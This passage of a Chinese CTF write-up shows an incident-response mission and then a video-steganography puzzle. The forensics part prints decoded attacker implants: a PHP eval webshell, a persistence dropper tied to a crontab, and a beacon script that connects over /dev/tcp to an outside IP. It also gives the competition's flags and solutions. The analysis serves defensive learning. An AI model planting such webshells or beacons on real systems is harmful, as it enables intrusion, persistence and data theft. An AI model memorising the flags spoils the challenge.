| 02:45:32 | `cat /var/www/html/application/database.php` | **偷数据库口令** |
| 02:46:19 | `ls -la /var/www/html/storage/parents_2026/`、`wc -l *.csv` | 摸清家长数据量 |
| 02:47:53 | `mkdir -p /var/www/html/public/static/.icache` | 建隐藏工作目录 |
| 02:48:40 | 写入 `.icache/.upd` | PHP 守护落地器 |
| 02:49:27 | 写入 `.icache/.beacon` | 外联心跳脚本 |
| 02:50:14 | 写入 `static/.loader.php` | 第二枚 webshell |
| 02:51:48 | `printf '*/5 * * * * php .icache/.upd' | crontab -` | **持久化** |
| 02:52:35 | `tar czf .icache/family_archive_1021.tar.gz storage/parents_2026 application/database.php` | **打包窃密** |
| 02:53:22+ | sha256、manifest.txt、`base64 -w0` 成 `.fam.b64` 经 `.loader.php` 外传 | 数据外带 |
| 02:58:04 | `touch -t 202503150420` 两枚 webshell | **伪造时间戳** |

两份植入物解码出来长这样（截取关键部分）：

`.icache/.upd` 是守护落地器，保证 webshell 和心跳死了就复活：

php

```php
1<?php
2$IC = '/var/www/html/public/static/.icache';
3$W  = '/var/www/html/public/static';
4exec("pgrep -f 'icache/\.beacon'", $o, $rc);
5if ($rc !== 0) { exec("nohup sh $IC/.beacon >/dev/null 2>&1 &"); }
6if (!is_file("$W/autoplay_a7f3.php")) { file_put_contents(...); }  // 重写webshell
7if (!is_file("$W/.loader.php"))       { file_put_contents(...); }
8foreach ([...两枚webshell] as $f) { touch($f, strtotime('2025-03-15 04:20:00')); }
```

`.icache/.beacon` 是外联心跳，30 秒一发：

sh

```sh
1#!/bin/sh
2IC=/var/www/html/public/static/.icache
3while :; do
4  date -u +%FT%TZ > "$IC/.hb"
5  if timeout 8 bash -c 'exec 3<>/dev/tcp/203.0.113.66/443' 2>/dev/null; then
6    echo "$(date -u +%FT%TZ) established 203.0.113.66:443 ..." >> "$IC/.trace"
7  fi
8  sleep 30
9done
```

`.loader.php` 只有 27 字节，一句话木马：

php

```php
1<?php @eval($_POST["k"]);?>
```

3. 落地物核实

webroot、进程、被偷的口令逐一确认：

shell

```shell
1franky@ret2shell-145-11-1792995112:~$ ls -la /var/www/html/public/static/
2-rw-r--r-- 1 www-data www-data   27 Mar 15  2025 .loader.php        # 时间戳是伪造的
3-rw-r--r-- 1 www-data www-data   28 Mar 15  2025 autoplay_a7f3.php  # 同上
4drwxr-xr-x 1 www-data www-data .icache
5franky@ret2shell-145-11-1792995112:~$ ls -la /var/www/html/public/static/.icache/
6.beacon  .hb  .trace  .upd  family_archive_1021.tar.gz  manifest.txt
7franky@ret2shell-145-11-1792995112:~$ ps aux | grep beacon
8www-data      26  0.0  0.0 sh /var/www/html/public/static/.icache/.beacon
9franky@ret2shell-145-11-1792995112:~$ cat /var/www/html/application/database.php
10    'hostname' => 'db.eden.internal',
11    'database' => 'eden_portal',
12    'username' => 'eden_portal',
13    'password' => 'Eden26_ParentDB!',
```

心跳进程真的活着（PID 26），数据库口令就是被 tar 进外带包的那份：`Eden26_ParentDB!`。T1-T5 证据链闭环。

4. 提交取证结论

shell

```shell
1franky@ret2shell-145-11-1792995112:~$ sudo strix submit T1 '/index/\think\app/invokefunction'
2[✔] T1 校验通过。 「记录在案。」
3franky@ret2shell-145-11-1792995112:~$ sudo strix submit T2 2026-10-18T02:41:07
4[✔] T2 校验通过。 「记录在案。」
5franky@ret2shell-145-11-1792995112:~$ sudo strix submit T3 203.0.113.66
6[✔] T3 校验通过。 「干得漂亮,继续。」
7franky@ret2shell-145-11-1792995112:~$ sudo strix submit T4 autoplay_a7f3.php
8[✔] T4 校验通过。 「记录在案。」
9franky@ret2shell-145-11-1792995112:~$ sudo strix submit T5 'Eden26_ParentDB!'
10[✔] T5 校验通过。 「这就是我要的响应速度。」
```

5. 处置

先封存两枚 webshell。封第一枚时总部提示”仍有 1 枚存活”，把 `.loader.php` 也封掉才算清干净：

shell

```shell
1franky@ret2shell-145-11-1792995112:~$ sudo strix quarantine /var/www/html/public/static/autoplay_a7f3.php
2[✔] 已封存 autoplay_a7f3.php → 取证封存区。 仍有 1 枚存活。
3franky@ret2shell-145-11-1792995112:~$ sudo strix quarantine /var/www/html/public/static/.loader.php
4[✔] 已封存 .loader.php → 取证封存区。
```

然后按”持久化 → 心跳 → 口令 → 漏洞”的顺序逐个拔除（rotate 依赖 T5 已完成，天然满足）：

shell

```shell
1franky@ret2shell-145-11-1792995112:~$ sudo strix purge-cron
2[✔] www-data 的持久化 crontab 已拔除。 「五分钟一跳的幽灵断气了。」
3franky@ret2shell-145-11-1792995112:~$ sudo strix kill-beacon
4[✔] 外联心跳进程已终结。 「线断了,这一刻它不再属于任何人。」
5franky@ret2shell-145-11-1792995112:~$ sudo strix rotate-db-pass
6[✔] 口令已轮换(仅此一次显示): Eden-6j5kSrkKelqh8JsP0Bwd
7franky@ret2shell-145-11-1792995112:~$ sudo strix patch
8[✔] 框架已升级至 5.0.24;原攻击手法再次尝试已失败,门户正常。
```

6. 复核收尾

shell

```shell
1franky@ret2shell-145-11-1792995112:~$ ls -la /var/www/html/public/static/
2-rw-r--r-- 1 root root 1460 Oct 25 16:10 style.css        # 只剩正常文件
3franky@ret2shell-145-11-1792995112:~$ ps aux | grep '[.]beacon'
4# 无输出，心跳进程为 0
5franky@ret2shell-145-11-1792995112:~$ grep -E '任务进度|Flag' ~/README.txt
6 任务进度 [10/10] ████████████████████
7 Flag: flag{a3ca1779-288d-e7a6-3ad6-9925c44bd761}
```

#### FLAG

flag

```
🚩flag{UUID}
```

### MISSION 08 「████████████」

#### Challenge

> <https://www.bilibili.com/video/BV1oSxV6iEh8/>

#### Solution

先说不在视频里的：视频简介存在零宽字符隐写

text

```
1本视频仅用于 SparkCTF ‌‌‌‌‌‌‌‌‌‌‍‍‌‍‌‌2026 的 Misc‌‌‌‌‌‌‌‌‌‌‍‌‍‍‍‍‌‌‌‌‌‌‌‌‌‌‍‍‌‍‍‍ 赛题‌‌‌‌‌‌‌‌‌‌‍‍‍‌‍‌ ‌‌‌‌‌‌‌‌‌‍‌‍‍‍‍‍‌‌‌‌‌‌‌‌‌‌‍‍‌‍‌‌MISSION 08 「‌‌‌‌‌‌‌‌‌‍‌‌‍‍‍‌████████████」，选手需要集齐‌‌‌‌‌‌‌‌‌‍‌‍‍‌‌‍ 7 块碎片并按序号顺序将碎片拼接起来后在外层套上‌‌‌‌‌‌‌‌‌‌‍‍‌‍‌‌ flag{‌‌‌‌‌‌‌‌‌‍‌‍‍‍‍‍‌‌‌‌‌‌‌‌‌‍‌‌‌‍‍‍..‌‌‌‌‌‌‌‌‌‌‍‍‌‌‍‍.} 后在平台提交进行校验。碎片会以“序号/7:碎片内容”的形式呈现。
```

![SparkCTF2026-29](./images/29.webp)

text

```
14/7:_4NY4_G3
```

把视频看完能听出来视频末尾有奇怪的声音，将音频提取为 WAV 并查看它的频谱图

bash

```bash
1ffmpeg -i challenge.mp4 -vn -acodec pcm_s16le -ar 44100 -ac 2 output.wav
```

![SparkCTF2026-30](./images/30.webp)

发现末尾藏有二维码，这样可能不太容易扫，将左边的刻度改成线性的然后调整一下范围就清晰多了

![SparkCTF2026-31](./images/31.webp)

text

```
11/7:0P3R4T10
```

至此视频画面外的就找完了，接下来找视频画面内的，最容易找到的就是在视频末尾的右下角（认真看完就给了）

![SparkCTF2026-32](./images/32.webp)

text

```
16/7:P34NUT5_
```

后面就按视频的时间顺序找了

第一关是一段整体缓慢横移的竖直黑白条纹遮挡了二维码

设屏障周期为 P 个像素、缝隙宽 S 个像素，第 k 帧的缝隙位置整体偏移 `k mod P`，隐藏图 T 的列 x 会在满足 `(x - k) mod P < S` 的帧里露出来，因此只要把**每一列**从”它作为缝隙”的那一帧里采样回来，按原位放好，就能拼出完整 T

我们按 480×270 的网格来处理画面（每格对应缩小前的 4×4 个像素块）：屏障周期 P = 6 格（3 格白缝 + 3 格黑障），缝的位置每帧右移 1 格

这么做的原因是让条纹周期对齐到整数像素和抗混叠降噪

这里有个渲染细节要注意，缝隙两端的格子一侧紧挨着黑障，编码器给它们渲染的亮度跟缝隙中间的格子不一样，跨帧平均会在重建图上产生逐列明暗交替的竖条纹，所以我们**只采样每个缝隙正中间的那一列**（它两侧都是白缝，渲染一致），这样就能避开这个问题

python

```python
1import cv2
2import numpy as np
3
4KB, CW, CH = 6, 480, 270
5VIDEO, START, N = "challenge.mp4", 36, 36 # 这里是从 36 帧后抽 36 出来处理
6
7cap = cv2.VideoCapture(VIDEO)
8cap.set(cv2.CAP_PROP_POS_FRAMES, START)
9frames = []
10for i in range(N):
11    ok, f = cap.read()
12    if not ok:
13        break
14    f = cv2.resize(f, (CW, CH), interpolation=cv2.INTER_AREA)
15    f = cv2.cvtColor(f, cv2.COLOR_BGR2GRAY)
16    frames.append(f.astype(np.float64))
17cap.release()
18
19xs = np.arange(CW)
20for off in range(KB):
21    out = np.zeros((CH, CW))
22    cnt = np.zeros(CW)
23    for k in range(len(frames)):
24        mask = ((xs - (k + off) % KB) % KB == 1)
25        out[:, mask] += frames[k][:, mask]
26        cnt[mask] += 1
27    out /= np.maximum(cnt, 1)
28    qa = ((out - out.min()) / (out.max() - out.min()) * 255).astype(np.uint8)
29    cv2.imwrite(str(off) + ".png", qa)
```

运行后能得到 6 张图，人选一张能看清二维码的扫码即可

![SparkCTF2026-33](./images/33.webp)

text

```
15/7:4KUW4KU_
```

第二关是去除马赛克

在视频的大约 3.6-6 秒之间，画面左下角有一块区域不参与滚动，且内容以 16 帧为周期循环变化，是典型的**点采样马赛克**

原理可以参考 [KoKuToru/de-pixelate_gaV-O6NPWrI: de-pixelate youtube video gaV-O6NPWrI](https://github.com/KoKuToru/de-pixelate_gaV-O6NPWrI) 这个项目（灵感也是来源于该项目），本题只需要用到简化版采样即可

python

```python
1import numpy as np
2import cv2
3
4def read_frames(path, width=None, height=None):
5    """读取视频全部帧，返回 (N, H, W) 灰度 float32 数组。"""
6    cap = cv2.VideoCapture(path)
7
8    frames = []
9    while True:
10        ok, frame = cap.read()
11        if not ok:
12            break
13        if width is not None and height is not None:
14            frame = cv2.resize(frame, (width, height), interpolation=cv2.INTER_AREA)
15        if frame.ndim == 3:
16            frame = cv2.cvtColor(frame, cv2.COLOR_BGR2GRAY)
17        frames.append(frame)
18    cap.release()
19
20    return np.stack(frames).astype(np.float32)
21
22def get_fps(path):
23    cap = cv2.VideoCapture(path)
24    fps = cap.get(cv2.CAP_PROP_FPS)
25    cap.release()
26    return float(fps)
27
28
29VIDEO = "challenge.mp4"
30fps = get_fps(VIDEO)
31cells = read_frames(VIDEO, 480, 270)
32print("frames:", cells.shape, "fps:", fps)
33
34mx, my, mw, mh = 36, 180, 96, 40
35B = 4
36T = np.full((mh, mw), -1.0)
37
38j0 = round(3.6 * fps)
39for j in range(min(round(2.4 * fps), len(cells) - j0)):   # 3.6–6.0 秒
40    reg = cells[j0 + j][my:my + mh, mx:mx + mw]
41    ox, oy = j % B, (j // B) % B
42    T[oy::B, ox::B] = reg[oy::B, ox::B]
43
44covered = T >= 0
45print("coverage: %.1f%%  (%d/%d)" %
46      (100 * covered.mean(), covered.sum(), covered.size))
47
48T_img = np.where(covered, T, 255).astype(np.uint8)
49cv2.imwrite("T_img.png", T_img)
```

![SparkCTF2026-34](./images/34.webp)

text

```
13/7:43304D
2504C335433
```

把 hex 部分解码得到 `C0MPL3T3`，也就是

text

```
13/7:C0MPL3T3
```

第三关是尝试还原磨砂玻璃马赛克处理后的二维码

先从视频中截出这部分模糊的二维码

![SparkCTF2026-35](./images/35.webp)

预期解是用维纳滤波恢复清晰图像并自动搜索最佳参数：

python

```python
1import numpy as np
2import cv2
3
4img = cv2.imread("challenge.png", cv2.IMREAD_GRAYSCALE)
5patch = img.astype(np.float64)
6fs_h, fs_w = patch.shape
7
8def wiener(crop, sigma, K):
9    """维纳去卷积"""
10    h, w = crop.shape
11    ksz = int(sigma * 6) | 1
12    g = cv2.getGaussianKernel(ksz, sigma)
13    psf = (g @ g.T); psf /= psf.sum()
14    P = np.zeros((h, w)); o = ((h - ksz) // 2, (w - ksz) // 2)
15    P[o[0]:o[0] + ksz, o[1]:o[1] + ksz] = psf
16    P = np.fft.ifftshift(P)
17    Hf = np.fft.fft2(P)
18    Obs = np.fft.fft2(crop)
19    return np.fft.ifft2(Obs * np.conj(Hf) / (np.abs(Hf) ** 2 + K)).real
20
21def norm_u8(img):
22    lo, hi = img.min(), img.max()
23    return np.clip((img - lo) / max(hi - lo, 1e-9) * 255, 0, 255).astype(np.uint8)
24
25PAD = 48
26crop = np.pad(patch, PAD, mode="reflect")
27M = PAD
28
29best = None
30for sg in (8.0, 10.0, 12.0):
31    for K in (0.05, 0.2, 1.0):
32        est = wiener(crop, sg, K)
33        qa = norm_u8(est[M:M + fs_h, M:M + fs_w])
34        score = cv2.Laplacian(qa, cv2.CV_64F).var()
35        if best is None or score > best[0]:
36            best = (score, sg, K, qa)
37
38score, sg, K, qa = best
39
40cv2.imwrite("challenge_restored.png", qa)
41print(f"best sigma={sg}, K={K}, sharpness={score:.1f}")
```

![SparkCTF2026-36](./images/36.webp)

然后微信扫码即可

既然前面提到了预期解那就说明是有非预期解了：直接将模糊图片提供给 AI 让它修复二维码即可（容错率还是太高了 ┐(´ω`)┌ ）

![SparkCTF2026-37](./images/37.webp)

text

```
12/7:N_STRIX_
```

最后一关是“视觉暂留（POV）”式隐写

在视频的大约 8-9 秒之间，画面上方的中央

处理方式是沿时间轴对每个像素求方差，取方差最小的 5% 分位作为自适应阈值选出时间上最稳定的像素，经开运算（5×5）去噪点、闭运算（15×15）填孔洞后取最大连通域的外接矩形并外扩 10 像素，得到稳定区域 ROI，最后在该 ROI 内对相邻帧做差分、取绝对值并沿时间轴累加，得到每个像素的时间累计变化量，归一化到 0–255 保存为热力图

python

```python
1import numpy as np
2import cv2
3
4VIDEO = "challenge.mp4"
5T0, T1 = 8.0, 9.0
6
7cap = cv2.VideoCapture(VIDEO)
8fps = cap.get(cv2.CAP_PROP_FPS) or 30.0
9i0, i1 = round(T0 * fps), round(T1 * fps)
10
11cap.set(cv2.CAP_PROP_POS_FRAMES, i0)
12frames = [f.astype(np.float32) for _ in range(i1 - i0) if cap.grab() and (f := cap.retrieve()[1]) is not None]
13cap.release()
14
15gray = np.stack(frames).mean(axis=-1)          # (N, H, W)
16N, H, W = gray.shape
17
18# 找时间上最稳定的区域(方差最小的 5%)
19t_var = gray.var(0)
20thr = np.percentile(t_var, 5)
21mask = (t_var <= thr).astype(np.uint8) * 255
22
23k_open, k_close = np.ones((5, 5), np.uint8), np.ones((15, 15), np.uint8)
24mask = cv2.morphologyEx(mask, cv2.MORPH_OPEN, k_open)
25mask = cv2.morphologyEx(mask, cv2.MORPH_CLOSE, k_close)
26
27cnts, _ = cv2.findContours(mask, cv2.RETR_EXTERNAL, cv2.CHAIN_APPROX_SIMPLE)
28x, y, w, h = cv2.boundingRect(max(cnts, key=cv2.contourArea)) if cnts else (0, 0, W, H)
29
30pad = 10
31y0, y1 = np.clip([y - pad, y + h + pad], 0, H)
32x0, x1 = np.clip([x - pad, x + w + pad], 0, W)
33
34# 稳定区域内逐像素的时间累计变化
35diff_sum = np.abs(np.diff(gray[:, y0:y1, x0:x1], axis=0)).sum(0)
36cv2.imwrite("diff_sum.png", cv2.normalize(diff_sum, None, 0, 255, cv2.NORM_MINMAX).astype(np.uint8))
```

![SparkCTF2026-38](./images/38.webp)

text

```
17/7:F0R_F4M1LY
```

#### FLAG

flag

```
🚩flag{0P3R4T10N_STRIX_C0MPL3T3_4NY4_G34KUW4KU_P34NUT5_F0R_F4M1LY}
```
